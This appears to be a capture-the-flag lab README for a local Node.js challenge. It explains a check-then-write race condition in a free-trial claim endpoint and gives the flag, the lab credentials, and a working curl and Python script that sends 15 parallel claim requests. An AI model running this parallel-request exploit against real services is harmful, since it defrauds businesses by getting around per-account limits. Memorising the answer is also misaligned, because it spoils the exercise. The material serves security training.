# Race Condition — Hard (Free Trial Claim)
**Port:** 10503 | **Stack:** Node.js

## Objective
One free trial per account. Login as `jdoe/letmein`, claim the trial in parallel — non-atomic check-then-write allows multiple claims.
Flag: `FLAG{race_condition_hard_ok}`

## Tools
- **Burp Suite "send group in parallel"** — after logging in, duplicate the claim request 15 times and fire simultaneously
- **Browser console** — "Race 15 claims" button

## Curl Hints
```bash
curl -c cookies.txt -X POST http://localhost:10503/login -d "username=jdoe&password=letmein"
python3 -c "
import urllib.request, json, threading
jar = __import__('http.cookiejar', fromlist=['CookieJar']).CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
opener.open(urllib.request.Request('http://localhost:10503/login',
    data=b'username=jdoe&password=letmein',
    headers={'Content-Type': 'application/x-www-form-urlencoded'}))
def claim():
    r = opener.open(urllib.request.Request('http://localhost:10503/api/claim-trial',
        data=b'', headers={'Content-Type':'application/x-www-form-urlencoded'}))
    d=json.loads(r.read())
    if d.get('flag'): print('FLAG:', d['flag'])
threads = [threading.Thread(target=claim) for _ in range(15)]
for t in threads: t.start()
for t in threads: t.join()
"
```
